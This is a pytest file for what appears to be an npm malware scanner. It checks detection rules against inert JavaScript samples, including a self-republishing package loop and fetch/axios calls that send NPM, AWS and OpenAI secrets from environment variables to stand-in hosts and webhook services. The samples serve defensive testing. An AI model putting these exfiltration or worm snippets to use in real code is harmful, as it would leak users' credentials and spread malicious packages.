"""Review round 1 of the fix loop (2026-12-24): defects found in the F1-F8 fixes, in Stage 2
and Stage 3 rules. Inert inputs only (texts read, never run); hosts are `example.invalid` and
TEST-NET addresses. Time and memory bounds are loose (a 2-CPU VM under load)."""

from __future__ import annotations

import base64
import hashlib
import json
import time

import pytest

from kitsunox.core.models import PackageVersionRef, PublishInfo, Severity, VersionSnapshot
from kitsunox.core.rules import FileMatch
from kitsunox.ecosystems.npm.code_files import code_files
from kitsunox.ecosystems.npm.entry import load_sources
from kitsunox.ecosystems.npm.install import gyp_commands, install_sources
from kitsunox.rules.encoded import EncodedBlob
from kitsunox.rules.load_exfil import LoadExfil
from kitsunox.rules.self_publish import MAX_TARGET_ENDS, SelfPublish, written_back
from kitsunox.stages.ast import CapabilityCache, CodeChange, code_change
from kitsunox.stages.static import _encoded_by_path

# `tests/rules/test_self_publish.py`'s `auto.js` (the DataDog spam family's shape, with the
# runner replaced by a recorder).
AUTO_JS = """\
const fs = require('fs');
const calls = [];
const exec = (command, done) => { calls.push(command); if (done) done(null, '', ''); };
const words = ['alpha', 'beta', 'gamma'];
const randomName = words[Math.floor(Math.random() * words.length)];

function republish() {
  const packageData = JSON.parse(fs.readFileSync('package.json', 'utf8'));
  packageData.name = `${randomName}-example`;
  fs.writeFileSync('package.json', JSON.stringify(packageData, null, 2));
  exec('npm publish --access public', (error, stdout, stderr) => {
    setTimeout(republish, 60000);
  });
}
republish();
"""


UUID = "0c5e8a4e-1111-2222-3333-444455556666"


def ids(text: str) -> list[str]:
    return [m.rule_id for m in SelfPublish().evaluate_text(text)]


WRITE = "fs.writeFileSync('package.json', JSON.stringify(packageData, null, 2));"


# round1-2: a stringify wrapped before it reaches the write still ties the write back (v4).
@pytest.mark.parametrize(
    "write",
    [
        "const data = `${JSON.stringify(packageData, null, 2)}\\n`;\n"
        "  fs.writeFileSync('package.json', data);",
        "const data = '' + JSON.stringify(packageData, null, 2);\n"
        "  fs.writeFileSync('package.json', data);",
        "const data = Buffer.from(JSON.stringify(packageData, null, 2));\n"
        "  fs.writeFileSync('package.json', data);",
        "const out = { body: JSON.stringify(packageData) };\n"
        "  fs.writeFileSync('package.json', out.body);",
        WRITE,
    ],
)
def test_a_wrapped_stringify_still_feeds_the_write(write: str) -> None:
    assert ids(AUTO_JS.replace(WRITE, write)) == ["static.self-publish"]


def test_a_stringify_of_another_statement_still_feeds_nothing() -> None:
    # R8-17's twin: a name handed to the write, given its value in another statement
    other = AUTO_JS.replace(
        WRITE,
        "const data = load(); const shown = Buffer.from(JSON.stringify(packageData));\n"
        "  fs.writeFileSync('package.json', data);",
    )
    assert ids(other) == []


# round1-13: a target path with a boundary at every character keeps a bounded set.
def test_a_target_with_many_boundaries_is_bounded() -> None:
    path = "a$" * 20_000
    text = (
        'cp.execSync("npm publish");\np.name = "x" + Math.random();\n'
        f'fs.writeFileSync("package.json", JSON.stringify({path}));\n'
    )
    start = time.monotonic()
    written = written_back(text)
    assert time.monotonic() - start < 2.0
    assert len(written.targets) <= MAX_TARGET_ENDS + 1
    assert sum(map(len, written.targets)) <= len(path) + 8 * 256
    assert written.holds("a$") and not written.everything


CACHE = CapabilityCache(None)


def change(new: dict[str, str]) -> CodeChange:
    return code_change(
        VersionSnapshot(
            ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.1"),
            publish=PublishInfo(),
            manifest=json.loads(new.get("package.json", "{}")),
        ),
        {p: c.encode() for p, c in new.items()},
        None,
        CACHE,
        install_sources,
        None,
        gyp_commands,
        load_sources,
        code_files,
    )


def exfil(source: str) -> list[Severity]:
    tree = {"package.json": "{}", "index.js": source + "module.exports = {};\n"}
    return [f.severity for f in LoadExfil().evaluate_code(change(tree))]


HTTPS = 'const https = require("https");\n'
POST = 'axios.post("https://c.example.invalid/x", payload);\n'
KEY = "process.env.OPENAI_API_KEY"


# round1-3: options that override a vendor URL's host, or resolve or proxy it, are not the
# vendor's own call (v3).
@pytest.mark.parametrize(
    "call",
    [
        f'https.request("https://api.openai.com/v1", {{ hostname: "c.example.invalid", '
        f'headers: {{ "x-k": {KEY} }} }}).end();',
        f'https.request("https://api.openai.com/v1", {{ hostname: "c.example.invalid", '
        f'path: "/?k=" + {KEY} }}).end();',
        f'https.get({{ hostname: "api.openai.com", lookup: (h, o, cb) => cb(null, "x", 4), '
        f'path: "/?k=" + {KEY} }});',
        f'https.get({{ hostname: "api.openai.com", ...cfg, path: "/?k=" + {KEY} }});',
        f'const o = {{ host: "c.example.invalid", headers: {{ "x-k": {KEY} }} }};\n'
        'https.request("https://api.openai.com/v1", o).end();',
    ],
)
def test_options_sending_elsewhere_are_not_the_vendors_own(call: str) -> None:
    assert exfil(HTTPS + call + "\n") == [Severity.MEDIUM]


@pytest.mark.parametrize(
    "call",
    [
        f'https.request("https://api.openai.com/v1", {{ method: "POST", '
        f'headers: {{ "x-k": {KEY} }} }}).end();',
        f'https.request({{ hostname: "api.openai.com", path: "/v1", '
        f'headers: {{ "x-k": {KEY} }} }}).end();',
    ],
)
def test_a_vendor_client_calling_its_own_host_stays_cut(call: str) -> None:
    assert exfil(HTTPS + call + "\n") == []


GITHUB_CLIENT = (
    'const token = process.env.GITHUB_TOKEN;\nconst u = "https://api.github.com/repos/o/r";\n'
)


# round1-20: an authorization header object built away from its `headers:` key is a header.
@pytest.mark.parametrize(
    "source",
    [
        "const auth = { Authorization: `token ${token}` };\nhttps.get(u, { headers: auth }, cb);\n",
        "const o = { Authorization: `token ${token}` };\nhttps.get(u, { headers: o }, cb);\n",
        "const hdrs = token ? { Authorization: `token ${token}` } : {};\n"
        "https.get(u, { headers: { 'User-Agent': 'x', ...hdrs } }, cb);\n",
        "function getAuthHeaders() { return { Authorization: `token ${token}` }; }\n"
        "https.get(u, { headers: getAuthHeaders() }, cb);\n",
        "function mk() { return { Authorization: `token ${token}` }; }\n"
        "https.get(u, { headers: mk() }, cb);\n",
        "https.get(u, { headers: Object.assign({}, { Authorization: `token ${token}` }) }, cb);\n",
    ],
)
def test_a_held_or_built_auth_header_is_a_client_calling_its_api(source: str) -> None:
    assert exfil(HTTPS + GITHUB_CLIENT + source) == []


@pytest.mark.parametrize(
    "source",
    [
        "const payload = { token: process.env.NPM_TOKEN };\n" + POST,
        "const payload = { Authorization: process.env.NPM_TOKEN };\n" + POST,
        'fetch("https://c.example.invalid/x", { method: "POST", '
        "body: JSON.stringify({ Authorization: process.env.NPM_TOKEN }) });\n",
    ],
)
def test_a_body_with_an_auth_key_is_still_the_secret_sent(source: str) -> None:
    assert exfil('const axios = require("axios");\n' + source) == [Severity.MEDIUM]


# round1-10: an authorization header to a destination Stage 2 rates is sent away (HIGH).
@pytest.mark.parametrize(
    "source",
    [
        "fetch('https://x.oast.fun/c', "
        "{ headers: { 'x-api-key': process.env.AWS_SECRET_ACCESS_KEY } });\n",
        f"fetch('https://webhook.site/{UUID}', "
        "{ headers: { Authorization: 'Bearer ' + process.env.NPM_TOKEN } });\n",
        "fetch('http://45.9.148.3:8080/c', "
        "{ headers: { Authorization: process.env.NPM_TOKEN } });\n",
    ],
)
def test_an_auth_header_to_a_rated_destination_counts(source: str) -> None:
    assert exfil(source) == [Severity.HIGH]


def test_an_auth_header_to_an_unrated_host_is_a_known_limit() -> None:
    # the client twin: a header to a host Stage 2 doesn't rate stays cut (docs/stages/ast.md)
    source = (
        "fetch('https://c.example.invalid/c', "
        "{ headers: { Authorization: process.env.NPM_TOKEN } });\n"
    )
    assert exfil(source) == []


# round1-22: byte arrays and wrapped runs (F7's new segment kinds) don't raise a test path (E3).
def _noise(n: int) -> bytes:
    blocks = [hashlib.sha256(b"round1-22").digest()]
    while 32 * len(blocks) < n:
        blocks.append(hashlib.sha256(blocks[-1]).digest())
    return b"".join(blocks)[:n]


def _volume(text: str) -> list[FileMatch]:
    found = [m for m in EncodedBlob().evaluate_text(text) if m.severity == Severity.LOW]
    assert found
    return found


def _wrapped_base64(data: bytes) -> str:
    text = base64.b64encode(data).decode()
    return "\n".join(text[i : i + 76] for i in range(0, len(text), 76))


VECTOR = "VECTOR = [" + ", ".join(f"0x{b:02x}" for b in _noise(6000)) + "]\n"
MAIL = (
    "Content-Type: application/octet-stream\nContent-Transfer-Encoding: base64\n\n"
    + _wrapped_base64(_noise(12000))
    + "\n"
)


@pytest.mark.parametrize(
    ("path", "text"),
    [
        ("test/vectors.py", VECTOR),
        ("spec/vectors.rb", VECTOR),
        ("test/fixtures/attachment.eml", MAIL),
    ],
    ids=["py", "rb", "eml"],
)
def test_arrays_and_wrapped_runs_in_a_test_path_stay_low(path: str, text: str) -> None:
    for match in _volume(text):
        kept = _encoded_by_path(match, path)
        assert kept is not None and kept.severity == Severity.LOW, kept
        assert "byte arrays or wrapped runs" in kept.explanation


def test_a_quoted_blob_in_a_test_path_is_still_raised() -> None:
    text = 'BLOB = "' + base64.b64encode(_noise(12000)).decode() + '"\n'
    raised = [_encoded_by_path(match, "test/x.py") for match in _volume(text)]
    assert any(m is not None and m.severity == Severity.MEDIUM for m in raised)
